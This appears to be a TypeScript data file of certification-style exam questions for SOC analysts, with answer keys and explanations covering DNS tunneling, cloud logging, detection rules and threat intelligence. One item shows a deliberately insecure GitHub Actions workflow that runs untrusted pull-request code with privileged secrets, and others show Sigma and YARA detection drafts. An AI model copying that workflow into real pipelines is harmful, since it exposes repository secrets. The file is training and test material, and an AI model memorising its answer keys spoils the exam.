        'Hex-encoded DNS tunneling/exfiltration smuggling data via unique TXT-record subdomains',
        'Normal browser DNS-over-HTTPS health probing verifying public root resolver latency',
        'Routine SPF/DKIM email verification executed automatically by corporate mail gateways',
      ],
      answer: 1,
      explain: 'Long, high-entropy hex-encoded labels under a single parent domain queried via TXT records indicate DNS tunneling/exfiltration (T1048.003). Decode the hex labels offline, check query frequency/volume, and pivot to the owning endpoint process.',
    },
    {
      index: 25,
      topic: 'C2 & Beaconing',
      q: `A team enables **1:100 sampled NetFlow** to reduce SIEM cost and reports "zero 60-second C2 beacons exist on our network." Which critique is MOST accurate?`,
      options: [
        'Sampling preserves all periodic 48-byte beacon intervals mathematically without any loss',
        '1:100 sampling drops tiny periodic flows first, breaking interval regularity/CoV checks',
        'Beaconing occurs exclusively over raw ICMP echo packets, which NetFlow never exports',
        'Increasing flow sampling to 1:1000 automatically highlights dormant sleep-masked C2',
      ],
      answer: 1,
      explain: 'Low-and-slow beacons send small regular packets (40–80 bytes). Under 1:100 sampling, most check-ins vanish completely, destroying Coefficient-of-Variation (CoV) regularity analysis. Always collect 1:1 flow metadata for beacon hunting.',
    },
    {
      index: 28,
      topic: 'Lateral Movement & Enterprise Protocols',
      q: `Your firewall blocks outbound connections to \`203.0.113.77\`, yet the workstation keeps reaching the attacker server seamlessly over port 443. Packet capture shows:
\`\`\`text
DNS A    -> 203.0.113.77 (blocked)
DNS AAAA -> 2001:db8::77 (allowed — connected!)
\`\`\`
Which containment gap explains this bypass?`,
      options: [
        'TCP Fast Open automatically rewrites blocked IPv4 headers into unblocked IPv4 routes',
        'Dual-stack Happy Eyeballs failed over to IPv6 because only the IPv4 rule was updated',
        'DNS caching servers transparently convert AAAA responses into encrypted QUIC tunnels',
        'State-table synchronization always drops IPv6 firewall rules whenever IPv4 blocks fire',
      ],
      answer: 1,
      explain: 'In dual-stack networks, Happy Eyeballs (RFC 8305) races IPv4 and IPv6 connections. Blocking only the A-record IPv4 address leaves the AAAA-record IPv6 route wide open — always verify and block both stacks.',
    },
    {
      index: 32,
      topic: 'Network Detection & Visibility',
      q: `An IDS rule fires repeatedly inside encrypted TLS 1.3 traffic:
\`\`\`text
Alert: ET WEB_SERVER Possible SQLi Attempt | Proto: TLSv1.3 | Decryption: OFF
\`\`\`
What is the MOST accurate assessment of this alert?`,
      options: [
        'The IDS sensor silently decrypted the TLS 1.3 payload and confirmed active SQL injection',
        'Content matches cannot inspect ciphertext; verify pre-encryption/handshake or app logs',
        'TLS 1.3 disables payload encryption for HTTP GET query strings containing SQL keywords',
        'Escalating the rule priority to Critical enables full packet inspection without keys',
      ],
      answer: 1,
      explain: 'Without TLS termination/decryption, payload content-match rules cannot inspect encrypted HTTP bodies or URIs. Treat the alert name skeptically, check whether a false byte pattern matched the handshake/record header, and inspect server/WAF/proxy logs.',
    },
    {
      index: 37,
      topic: 'IPv6 & Dual-Stack',
      q: `A host generates rotating IPv6 addresses daily, breaking your analyst's host-level IOC watchlist. Look at the observed addresses below:
\`\`\`text
2001:db8:44:10::9a3f:12c1:88ab:4011
2001:db8:44:10::4e10:9b22:1f00:c742
\`\`\`
Which pivot strategy is BEST?`,
      options: [
        'Track only the final 16 bits because RFC 4941 freezes that suffix per operating system',
        'Pivot on the /64 prefix plus DHCPv6/switch-MAC/endpoint telemetry, not the privacy IID',
        'Disable IPv6 detection rules completely because rotating addresses make logs unusable',
        'Convert the IPv6 string directly into an IPv4 /24 subnet using simple decimal division',
      ],
      answer: 1,
      explain: 'IPv6 privacy extensions (RFC 8981) intentionally randomize the lower 64-bit interface identifier (IID) per network/session. Anchor investigations on the stable /64 prefix joined with MAC, DHCPv6 leases, and endpoint process telemetry.',
    },
    {
      index: 41,
      topic: 'Wireless & Remote Access',
      q: `An employee clicks a phishing lure while working from home on a **split-tunnel corporate VPN**. During incident scoping, which statement is MOST honest?`,
      options: [
        'Corporate web-proxy logs guarantee full URL visibility because the VPN stayed connected',
        'Internet browsing exited locally, bypassing corporate sensors — state the gap explicitly',
        'Split tunneling encrypts attacker payloads twice so EDR cannot inspect browser processes',
        'Perimeter IDS sensors automatically inspect all home-router Wi-Fi frames by default',
      ],
      answer: 1,
      explain: 'Under split tunneling, only corporate RFC 1918/internal routes enter the VPN; public internet browsing goes straight out the user home ISP, bypassing corporate proxies and NDR taps. Pivot to endpoint EDR/browser history and state the network blind spot honestly.',
    },
  ],

  cloud: [
    {
      index: 0,
      topic: 'Cloud Operations',
      q: `An attacker modifies an AWS S3 bucket policy to grant external read access, and then reads 400 sensitive parquet files. Which two log sets are required to prove BOTH actions?`,
      options: [
        'CloudTrail management events for the policy edit; S3 data events for the actual reads',
        'VPC Flow Logs for the policy edit; AWS Billing exports for the exact S3 filenames read',
        'AWS Config snapshots for the policy edit; Route 53 DNS logs for downloaded object bytes',
        'CloudTrail management events alone automatically list every GetObject read by default',
      ],
      answer: 0,
      explain: 'Core cloud & SC-200 plane rule: management-plane logs capture control-plane writes (`PutBucketPolicy`), NOT data-plane reads (`GetObject`). Without S3 Data Events (or GCP Data Access / Azure Storage Diagnostic Data logs), you cannot claim objects were or were not read.',
    },
    {
      index: 6,
      topic: 'Identity & Sign-ins',
      q: `You need to detect non-human/service-principal token abuse in Microsoft Sentinel. Which Entra ID table should you query FIRST alongside \`AuditLogs\`?`,
      options: [
        'AADServicePrincipalSignInLogs — captures workload/app registration sign-in activity',
        'EmailAttachmentInfo — captures SHA-256 hashes of inbound Office email attachments',
        'DeviceImageLoadEvents — captures DLL and kernel driver loads on Windows endpoints',
        'SecurityAlert — captures solely end-user self-service password reset notifications',
      ],
      answer: 0,
      explain: 'SC-200 Domain 2 / Cloud identity trap: standard `SigninLogs` focuses on interactive user sign-ins. Service principals, managed identities, and OAuth app registrations log inside `AADServicePrincipalSignInLogs` (with secret/key additions inside `AuditLogs`).',
    },
    {
      index: 21,
      topic: 'M365 & BEC',
      q: `Following an AiTM phish, an analyst inspects the Exchange audit output below:
\`\`\`text
Operation: New-InboxRule | Parameters: MoveToFolder="RSS Feeds", SubjectContains="Invoice"
\`\`\`
Which SECOND check is MOST important before closing the BEC investigation?`,
      options: [
        'Check Outlook desktop font settings on the user workstation for suspicious text sizing',
        'Audit OAuth app consents, MFA methods, external forwarding, and sent-mail payment lures',
        'Delete the mailbox permanently so historical mail evidence cannot pollute archive search',
        'Change the user email display name alone without revoking active cloud refresh tokens',
      ],
      answer: 1,
      explain: 'Hidden inbox rules (MoveToFolder "RSS Feeds" / "Conversation History") conceal attacker threads. Always check full persistence and blast radius: active sessions (revoke first), newly registered MFA methods, OAuth consents, transport/forwarding rules, and sent-folder lures to external vendors.',
    },
    {
      index: 29,
      topic: 'AWS',
      q: `An AWS engineer attaches \`s3:*\` Allow directly to an IAM user inside a member account, yet every S3 call still fails with \`AccessDenied\`. Look at the Organization policy below:
\`\`\`json
{"Effect":"Deny","Action":"s3:DeleteBucket","Resource":"*"}
\`\`\`
Which rule explains why the IAM Allow could NOT override this Deny?`,
      options: [
        'IAM users automatically expire whenever attached policies reference wildcard resources',
        'Organization SCPs act as un-bypassable upper-bound guardrails; explicit Deny always wins',
        'CloudTrail logging must be disabled inside the region before S3 permissions take effect',
        'S3 bucket encryption keys silently convert all IAM Allow statements into implicit Denies',
      ],
      answer: 1,
      explain: 'In AWS IAM evaluation logic, an explicit Deny anywhere — including an Organization Service Control Policy (SCP) — ALWAYS overrides every Allow inside the account IAM policy.',
    },
    {
      index: 34,
      topic: 'Data Exposure',
      q: `A suspected GCP Spanner database exfiltration returns **zero rows** in Data Access audit logs:
\`\`\`text
Log: cloudaudit.googleapis.com/data_access | Matches: 0 | Retention: 30d
\`\`\`
Before stating "the database was NOT read," what must you verify FIRST?`,
      options: [
        'Whether Data Access audit logging was actually enabled on Spanner before the incident',
        'Whether the GCP project billing card passed automated monthly tax-exempt verification',
        'Whether Cloud DNSSEC signing was enabled across unrelated public marketing zone records',
        'Whether the SOC analyst workstation runs Chrome or Firefox when viewing Cloud Console',
      ],
      answer: 0,
      explain: 'GCP Admin Activity logs are always-on (free, 400 days), whereas Data Access logs are **opt-in per service and priced**. Zero Data Access rows on an unenrolled service proves nothing — always verify enrollment inventory before claiming "no reads."',
    },
    {
      index: 37,
      topic: 'Hybrid Identity',
      q: `Which set represents the **Tier-0 hybrid identity bridge** assets that require exhaustive, not merely statistical, monitoring?`,
      options: [
        'Entra Connect sync account, federation/ADFS token-signing certs, Seamless SSO account',
        'Standard conference-room booking mailboxes, lobby guest Wi-Fi SSIDs, and print queues',
        'Public marketing CDN buckets, static FAQ web pages, and external status-page RSS feeds',
        'Decommissioned legacy dev laptops stored unplugged inside locked regional stockrooms',
      ],
      answer: 0,
      explain: 'Compromising the hybrid identity bridge (Entra Connect/Sync account, ADFS token-signing cert, AZUREADSSOACC) allows forging tokens across the entire cloud tenant (Golden SAML). The asset list is tiny enough to monitor exhaustively.',
    },
    {
      index: 40,
      topic: 'Conditional Access & PIM',
      q: `Your team plans to roll out a strict Conditional Access policy requiring compliant devices and phishing-resistant MFA for all admins. Which deployment step prevents a tenant-wide lockout?`,
      options: [
        'Enable the policy immediately in Block mode on Friday evening without prior simulation',
        'Run Report-only mode first and run a would-block census covering break-glass/legacy auth',
        'Disable all existing MFA policies first so users encounter fewer interactive prompts',
        'Add every corporate administrator permanently into the global trusted-IP exclusion list',
      ],
      answer: 1,
      explain: 'SC-200 / SC-300 best practice: always deploy Conditional Access policies in Report-only mode first, inspect the "would-block" sign-in census to catch break-glass accounts and legacy service flows, then enforce.',
    },
    {
      index: 45,
      topic: 'Defender & XDR',
      q: `An attacker initiates a multi-stage BEC + lateral-movement attack across Defender XDR. Which automated capability halts compromised accounts and isolates affected devices within seconds?`,
      options: [
        'Defender XDR Automatic Attack Disruption using cross-workload signal correlation',
        'Manual quarterly Excel risk-register reviews updated during board audit cycles',
        'Static hourly CSV email summaries sent automatically to regional help-desk queues',
        'Disabling Defender for Identity sensors temporarily to minimize duplicate alerts',
      ],
      answer: 0,
      explain: 'SC-200 Domain 1 & 2 highlight Defender XDR Automatic Attack Disruption: correlating high-confidence signals across Endpoint, Identity, Email, and Cloud Apps to autonomously contain compromised users (DisableUser) and isolate devices (ContainDevice) at machine speed.',
    },
    {
      index: 51,
      topic: 'Kubernetes & Containers',
      q: `Review the Kubernetes API audit record excerpt below from a production cluster:
\`\`\`json
{"verb":"create","objectRef":{"resource":"pods","subresource":"exec","namespace":"prod"},
 "user":{"username":"system:serviceaccount:dev:ci-runner"}}
\`\`\`
Which risk stands out IMMEDIATELY?`,
      options: [
        'Read-only health probe polling pod status inside its own assigned development space',
        'A dev-namespace service account opening interactive exec across namespaces into prod',
        'Routine container image garbage collection freeing unused cached disk layers nightly',
        'Standard kubelet TLS client certificate renewal executed automatically by Kubernetes',
      ],
      answer: 1,
      explain: 'A service account scoped to `dev` performing `pods/exec` inside `prod` indicates severe cross-namespace RBAC over-privilege or lateral container compromise. Inspect the RBAC ClusterRoleBinding, exec command args, and runtime shell telemetry immediately.',
    },
    {
      index: 56,
      topic: 'CI/CD & Supply Chain',
      q: `Review the GitHub Actions workflow snippet below:
\`\`\`yaml
on: pull_request_target
steps:
  - uses: actions/checkout@v4
    with: { ref: \${{ github.event.pull_request.head.sha }} }
  - run: npm test
\`\`\`
Why is this pattern a critical Poisoned Pipeline Execution (T1677) risk?`,
      options: [
        'It executes untrusted fork PR code with access to privileged base-repo secrets/tokens',
        'Using `actions/checkout@v4` disables TLS verification during repository cloning calls',
        'Running `npm test` automatically opens inbound RDP ports on GitHub-hosted runners',
        'YAML comments prevent GitHub audit logs from recording pull-request merge timestamps',
      ],
      answer: 0,
      explain: '`pull_request_target` runs in the privileged base-repo context with write tokens and repository secrets. Checking out and executing the untrusted PR head SHA gives any external contributor direct secret exfiltration and self-hosted runner pivot (T1677).',
    },
  ],

  det: [
    {
      index: 0,
      topic: 'Detection Lifecycle',
      q: `A detection rule shows this monthly telemetry trend right after Tuesday's EDR agent upgrade:
\`\`\`text
Jan: 312 fires | Feb: 328 fires | Mar: 309 fires | Apr (post-upgrade): 4 fires
\`\`\`
Which conclusion is MOST defensible FIRST?`,
      options: [
        'Adversaries abandoned the technique entirely the exact morning the agent patched',
        'Suspect a field/schema rotation or ingestion drop; verify field population immediately',
        'Close the backlog item and promote the engineer for achieving a 99% noise reduction',
        'Raise alert severity from Medium to Critical so the remaining 4 fires page louder',
      ],
      answer: 1,
      explain: 'Silence and safety look identical on a fire-rate chart. A sudden cliff immediately following an agent update strongly suggests a renamed/dropped field or parser regression — run field-population and positive emission tests before celebrating.',
    },
    {
      index: 6,
      topic: 'Telemetry & Coverage',
      q: `You configure Windows Security Events ingestion via the **Azure Monitor Agent (AMA)** into Microsoft Sentinel. How should you select ONLY the required security Event IDs to control cost?`,
      options: [
        'Use a Data Collection Rule (DCR) with curated Event Filter Sets or custom XPath',
        'Install the retired legacy MMA agent alongside AMA to duplicate every raw log line',
        'Ingest every verbose channel to hot tier first and delete unwanted rows once monthly',
        'Disable Windows Event Log forwarding completely on domain controllers during peaks',
      ],
      answer: 0,
      explain: 'SC-200 Domain 1 core objective: AMA uses Data Collection Rules (DCRs) with Event Filter Sets (All, Minimal, Common, or Custom XPath expressions) to filter Windows Security Events at the source before ingestion charges accrue.',
    },
    {
      index: 12,
      topic: 'Sigma & Rule Authoring',
      q: `Review the Sigma detection draft below:
\`\`\`yaml
detection:
  selection:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains: '-enc'
  condition: selection
\`\`\`
Which change BEST cuts false positives without breaking recall against obfuscated cradles?`,
      options: [
        'Match parent/execution context (Office, WMI, Explorer, Temp) or add benign-corpus tests',
        'Restrict the rule strictly to one hardcoded MD5 hash from yesterday’s malware sample',
        'Change `condition: selection` to `condition: not selection` to reduce alert counts',
        'Match only uppercase `-ENC` so lowercase command-line variations stop triggering noise',
      ],
      answer: 0,
      explain: 'Raw `-enc` catches legitimate admin scripts; adding contextual lineage (unusual parent processes, download/hidden flags, non-admin hosts) AND testing against a benign corpus preserves variant recall while suppressing routine admin noise.',
    },
    {
      index: 19,
      topic: 'Detection-as-Code',
      q: `Which CI check pair MUST pass before a new detection rule merges to production under Detection-as-Code?`,
      options: [
        'Positive synthetic variant emissions AND negative benign-corpus false-positive checks',
        'Manual spell-checking of the rule title AND verifying commit author job title status',
        'A single exact-payload replay AND confirming the rule creates zero tickets overnight',
        'Visual screenshot review of the SIEM UI AND approving permanent global allow-lists',
      ],
      answer: 0,
      explain: 'Strong detection CI runs BOTH positive tests (emulating attack variants, not just one exact string) AND negative tests (benign corpus: backups, CI runners, scanners) plus schema/field-population linting.',
    },
    {
      index: 24,
      topic: 'YARA',
      q: `An analyst proposes the YARA rule below to hunt a packed stealer across 500,000 disk files:
\`\`\`yara
rule Generic_Bad {
  strings: $a = "http" $b = "cmd"
  condition: $a or $b
}
\`\`\`
What is the MOST critical flaw?`,
      options: [
        'The rule lacks unique byte/API/opcode anchors and will flood hits across benign binaries',
        'YARA syntax forbids defining string identifiers shorter than twelve characters in length',
        'YARA engines automatically skip any file containing standard ASCII protocol substrings',
        'Using `or` causes YARA to scan files only inside the Linux `/tmp` directory tree',
      ],
      answer: 0,
      explain: 'Common ASCII strings like "http" or "cmd" combined with `or` match huge swaths of legitimate software and scripts. Anchor YARA rules on distinctive code sequences, rare strings/constants, filesize bounds, and file-type magic bytes (`uint16(0) == 0x5A4D`).',
    },
    {
      index: 29,
      topic: 'Testing & Metrics',
      q: `A pre-ship field-population audit checks whether the three fields required by a new rule appear across live endpoint events:
\`\`\`text
DeviceName: 99.8% | InitiatingProcessFileName: 98.4% | CommandLine: 52.1%
\`\`\`
Which engineering decision is BEST?`,
      options: [
        'Ship the rule immediately and ignore missing CommandLine rows during live alerts',
        'Block shipment and fix upstream CommandLine telemetry (<70%) before turning on paging',
        'Rename the alert severity to Informational and keep paging on-call analysts blindly',
        'Delete the DeviceName check so the average field-population percentage rises cleanly',
      ],
      answer: 1,
      explain: 'Field-population gate discipline: >95% ship; 70–95% scope explicitly and track gaps; <70% fix the upstream sensor/parser first. Shipping a rule dependent on a 52%-populated field guarantees silent blind spots.',
    },
    {
      index: 33,
      topic: 'Tuning & Exclusions',
      q: `A detection engineer adds a permanent exclusion \`ParentImage = "C:\\Tools\\backup.exe"\` with no owner, no recall note, and no review date. Why does this create compounding security risk?`,
      options: [
        'Exclusions force SIEM ingestion engines to re-index historical cold archives nightly',
        'Silent permanent bypasses rot when tools retire or attackers masquerade inside that path',
        'Sigma converters refuse to export YAML rules containing more than two exclusion lines',
        'Adding exclusions automatically disables MFA enforcement for the excluded service host',
      ],
      answer: 1,
      explain: 'Unbounded exclusions accumulate silent blind spots ("exclusion debt"). Every exclusion must carry a ticketed justification, a recall-risk statement, a named owner, and a review/expiry date (e.g., 90 days) audited quarterly.',
    },
    {
      index: 37,
      topic: 'Intel-Driven Detection',
      q: `When operationalizing a threat advisory with both volatile IOCs (domains/hashes) and durable TTP behaviors, which pairing strategy is BEST?`,
      options: [
        'Build durable behavioral rules for the TTPs; sweep IOCs via expiring watchlists/retro-hunt',
        'Write permanent Critical paging rules exclusively for every IP address listed in the PDF',
        'Ignore TTP descriptions completely because behavioral analytics require zero maintenance',
        'Delay building any detections until the adversary publishes a second follow-up campaign',
      ],
      answer: 0,
      explain: 'Per the Pyramid of Pain, IPs and hashes rotate quickly; turn them into expiring watchlists and retrospective hunts while investing durable detection-engineering cycles into the adversary TTP behaviors.',
    },
    {
      index: 40,
      topic: 'SPL & KQL Authoring',
      q: `Review the Sentinel KQL analytics query below intended to run every 5 minutes:
\`\`\`kql
SecurityEvent
| where TimeGenerated > ago(5m)
| where EventID == 4625
| summarize Fails = count() by TargetAccount, IpAddress
| where Fails >= 20
\`\`\`
Which subtle reliability flaw affects this rule during real SIEM ingestion?`,
      options: [
        'Ingestion lag can delay 4625 events past `ago(5m)`, silently missing real brute-force bursts',
        'KQL prohibits mixing `summarize count()` with numeric comparison operators like `>= 20`',
        'Windows SecurityEvent stores failed logons strictly under EventID 4624 rather than 4625',
        'Filtering on `IpAddress` disables Sentinel incident grouping across correlated alerts',
      ],
      answer: 0,
      explain: 'SC-200 Sentinel rule craft: real-world ingestion lag (often 3–10 minutes) causes tight `ago(5m)` lookbacks on scheduled rules to miss delayed events. Use a wider lookback / evaluation window or ingestion-time offset, plus account for duplicate alert suppression.',
    },
    {
      index: 45,
      topic: 'Telemetry Internals',
      q: `When designing detections across Linux production servers, which visibility advantage distinguishes **eBPF** from relying solely on \`/var/log/auth.log\`?`,
      options: [
        'eBPF observes kernel syscalls, execve, sockets, and file ops even if userspace logs truncate',
        'eBPF encrypts outbound HTTPS packets inside browser memory without managing certificates',
        'eBPF replaces firewall ACLs completely by dropping unauthorized physical Ethernet cables',
        'eBPF disables all root shell sessions permanently across every Kubernetes worker node',
      ],
      answer: 0,
      explain: 'eBPF instruments kernel events directly (process execution, network connects, file opens, container namespaces) with low overhead, providing independent telemetry even when attackers clear userspace shell history or bypass noisy wrapper logs.',
    },
  ],

  cti: [
    {
      index: 0,
      topic: 'Intel Lifecycle',
      q: `A CISO submits the request: "Tell me everything happening with ransomware this year." As CTI lead, which rewrite converts this into an actionable **Priority Intelligence Requirement (PIR)**?`,
      options: [
        'List all global ransomware news headlines published across social media each Friday',
        'Which initial-access brokers target our sector SaaS stack, and what TTPs precede ransom?',
        'Collect every public MD5 hash associated with ransomware families since calendar year 2018',
        'Rank vendor antivirus marketing brochures mentioning zero-day ransomware protection rates',
      ],
      answer: 1,
      explain: 'A strong PIR is specific, decision-linked, time-bounded, and tied to the organization threat model/stack so collection and analysis drive concrete defensive action (detections, patching, hunting) instead of unfocused news clipping.',
    },
    {
      index: 6,
      topic: 'Collection & Feeds',
      q: `An analyst receives an unverified underground-forum post graded \`E4\` (Admiralty Code) claiming a zero-day exploit affects your core VPN gateway. What does \`E4\` mean, and what is NEXT?`,
      options: [
        'Completely reliable source + confirmed fact; immediately power off all company VPN hubs',
        'Unreliable source + doubtful information; seek independent corroboration before escalating',
        'Verified vendor advisory + active exploitation; publish TLP:CLEAR press release globally',
        'Trusted government cert + probable truth; suppress logging temporarily to protect assets',
      ],
      answer: 1,
      explain: 'Admiralty Scale (NATO): A–F grades source reliability (E = unreliable) and 1–6 grades information credibility (4 = doubtful). Treat E4 as a weak lead requiring independent verification (vendor advisories, telemetry checks, secondary trusted sources) — never an automatic emergency outage.',
    },
    {
      index: 12,
      topic: 'Analysis Techniques',
      q: `Using **Analysis of Competing Hypotheses (ACH)** across two rival hypotheses (H1: external intrusion vs H2: misconfigured CI runner), which evidence step carries the MOST diagnostic value?`,
      options: [
        'Collecting extra screenshots that fit smoothly with the analyst initial favorite hypothesis',
        'Weighting evidence that actively **disproves** one hypothesis while surviving scrutiny',
        'Counting raw total log lines matching H1 regardless of whether they also match H2 equally',
        'Deleting H2 from the matrix early so the team finishes the executive slide deck faster',
      ],
      answer: 1,
      explain: 'ACH fights confirmation bias by prioritizing *diagnosticity* — evidence inconsistent with rival hypotheses carries far more weight than pile-ons of consistent evidence that could explain both H1 and H2 equally.',
    },
    {
      index: 19,
      topic: 'Actor Tracking',
      q: `A vendor rebrands an intrusion cluster from \`FIN-Example\` to a new animal name, while your internal telemetry sees identical loader mutexes, staging intervals, and rare C2 cert chains. How should you track it?`,
      options: [
        'Archive all prior detections immediately because the vendor changed the external label',
        'Anchor internal tracking on stable cluster IDs and observed TTP/infra envelopes, alias vendors',
        'Merge the cluster automatically with every unrelated group operating from the same country',
        'Wait six months until three separate news articles agree on a single permanent actor name',
      ],
      answer: 1,
      explain: 'Vendor naming schemes diverge and change frequently. Mature CTI programs maintain immutable internal cluster IDs anchored in observed TTPs and infrastructure envelopes, attaching external vendor names as searchable aliases.',
    },
    {
      index: 21,
      topic: 'Attribution',
      q: `Review the draft executive sentence below:
\`\`\`text
"We observed phishing emails from 198.51.100.90; therefore APT-Example is stealing our R&D."
\`\`\`
Which revision meets professional estimative-language rigor?`,
      options: [
        'Add bold red exclamation marks so executives treat the claim as 100% certain fact',
        'Separate observed artifacts, assessed linkage with confidence + basis, and stated unknowns',
        'Replace the IP address with an unverified dark-web handle to increase narrative urgency',
        'Delete the word "observed" and simply state "APT-Example breached our R&D environment"',
      ],
      answer: 1,
      explain: 'Rigorous CTI never collapses observed telemetry, assessed attribution, and unverified impact into one sentence. State facts (observed email/IP), assessment with calibrated confidence + analytic basis, and explicit unknowns.',
    },
    {
      index: 24,
      topic: 'Platforms & Standards',
      q: `An ISAC partner sends a sensitive sector-specific attack brief marked **\`TLP:AMBER+STRICT\`**. Who may receive this brief?`,
      options: [
        'Only members of your own organization who have a direct operational need to know',
        'Anyone in your organization plus external third-party clients and public customers',
        'Public cybersecurity blogs and social media feeds after redacting the sender name',
        'Any global peer company participating in an unrelated industry sharing community',
      ],
      answer: 0,
      explain: 'TLP 2.0 (FIRST) distinction: `TLP:AMBER` allows sharing with your organization AND clients; `TLP:AMBER+STRICT` restricts distribution strictly to your own organization (no clients, no external forwarding). Note: `TLP:WHITE` is retired — use `TLP:CLEAR`.',
    },
    {
      index: 29,
      topic: 'Operationalization',
      q: `Your CTI team publishes a polished weekly STIX 2.1 bundle, yet the SOC closes zero extra detections or hunts from it. Review the STIX snippet below:
\`\`\`json
{"type":"indicator","pattern":"[ipv4-addr:value = '203.0.113.19']","valid_from":"2026-12-01T00:00:00Z"}
\`\`\`
Which addition BEST closes the operational loop?`,
      options: [
        'Attach valid_until expiry, confidence, relationship to TTP/attack-pattern, and owner task',
        'Increase the font size of the weekly PDF cover page distributed to senior executives',
        'Remove all timestamps so indicators stay permanently active inside firewall blocklists',
        'Duplicate the identical IP object ten times to raise total indicator-feed KPI counts',
      ],
      answer: 0,
      explain: 'Bare indicators with no expiration (`valid_until`), confidence score, `relationship` to `attack-pattern`/`campaign`, or actionable hunt/detection handoff create noise rather than value. Link objects so SOC engineers can age IOCs and defend TTPs.',
    },
    {
      index: 34,
      topic: 'Reporting',
      q: `You are briefing the CISO for 90 seconds on an active third-party OAuth supply-chain compromise. Which report ordering is BEST?`,
      options: [
        'Start with 12 pages of historical actor lore, burying impacted tenants on the last slide',
        'Put Bottom Line Up Front (BLUF): impact, confidence, required decisions, then evidence',
        'Present raw unparsed JSON CloudTrail events chronologically from oldest line to newest',
        'Omit confidence limits and unknowns entirely so the briefing sounds maximally decisive',
      ],
      answer: 1,
      explain: 'Executive CTI products lead with BLUF (Bottom Line Up Front): what happened/why it matters now, assessed confidence, and the exact decision or action requested — followed by structured supporting evidence and stated gaps.',
    },
    {
      index: 45,
      topic: 'Malware Intelligence',
      q: `A seeded honeytoken AWS key appears inside a public stealer-log listing 11 days BEFORE anyone attempts to authenticate with it. What does that pairing provide?`,
      options: [
        'An early, weaker harvest indicator alerting defenders before active exploitation hits',
        'Proof that the honeytoken was defective because attackers should trip it within one hour',
        'Automatic confirmation that AWS IAM password rotation failed inside production accounts',
        'Justification to delete all deception canaries permanently to stop dark-web indexing',
      ],
      answer: 0,
      explain: 'Stealer-log monitoring catches credential *harvest/listing* (earlier, weaker signal) while honeytoken tripwires fire on *use* (later, high-confidence alert). Pairing both gives defenders advance warning and a reliable containment tripwire.',
    },
    {
      index: 47,
      topic: 'Infrastructure Intelligence',
      q: `Following a high-profile botnet/infostealer takedown, an analyst claims "the threat is permanently eliminated." Which post-takedown intelligence posture is MOST accurate?`,
      options: [
        'Expect infrastructure churn and MaaS rebranding; arm behavioral tripwires for resurgence',
        'Retire every behavioral detection rule immediately because seized domains cannot return',
        'Monitor strictly the seized domain names forever, ignoring newly registered ASN space',
        'Pause all dark-web/stealer-log collection for twelve months after law-enforcement press',
      ],
      answer: 0,
      explain: 'Major takedowns (e.g. Lumma-class disruptions) raise adversary cost temporarily but rarely eliminate operators or affiliate ecosystems permanently. Track affiliate migration, new infrastructure fingerprints, and keep behavioral detections armed.',
    },
  ],
}

/**
 * Apply the SC-200 / CySA+ V4 exhibit & judgment upgrade overlay to the 7 exams.
 * Validates exact index bounds, exact topic match, and never overwrites a caseFile item.
 */
export function applySc200ExamUpgrades(exams: SocExam[]): SocExam[] {
  return exams.map((exam) => {
    const patches = SC200_EXAM_UPGRADES[exam.id]
    if (!patches?.length) return exam
    const questions: ExamQuestion[] = exam.questions.map((q) => q)
    for (let pi = 0; pi < patches.length; pi++) {
      const p = patches[pi]!
      const target = questions[p.index]
      if (!target) {
        throw new Error(`SC200_EXAM_UPGRADES(${exam.id}): out-of-range index ${p.index}`)
      }
      if (target.caseFile) {
        throw new Error(`SC200_EXAM_UPGRADES(${exam.id}): refusing to overwrite caseFile at index ${p.index}`)
      }
      if (target.topic !== p.topic) {
        throw new Error(`SC200_EXAM_UPGRADES(${exam.id}): topic mismatch at ${p.index} (${target.topic} !== ${p.topic})`)
      }
      questions[p.index] = {
        topic: p.topic,
        q: p.q,
        options: [...p.options],
        answer: p.answer,
        explain: p.explain,
      }
    }
    return balanceExam({ ...exam, questions })
  })
}
